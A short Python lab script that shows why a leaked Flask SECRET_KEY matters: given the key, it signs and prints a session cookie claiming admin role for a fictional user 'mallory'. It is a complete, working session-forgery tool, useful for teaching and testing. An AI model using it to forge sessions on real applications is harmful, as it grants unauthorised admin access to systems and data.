#!/usr/bin/env python3
"""forge_session.py KEY: LAB ONLY. Shows why a leaked Flask SECRET_KEY matters: anyone holding it can sign
a session cookie the app will trust. Prints a cookie for a fictional 'mallory' with role admin."""
import sys
from flask import Flask
from flask.sessions import SecureCookieSessionInterface
app = Flask("forge"); app.secret_key = sys.argv[1]
print(SecureCookieSessionInterface().get_signing_serializer(app).dumps({"user": "mallory", "role": "admin"}))
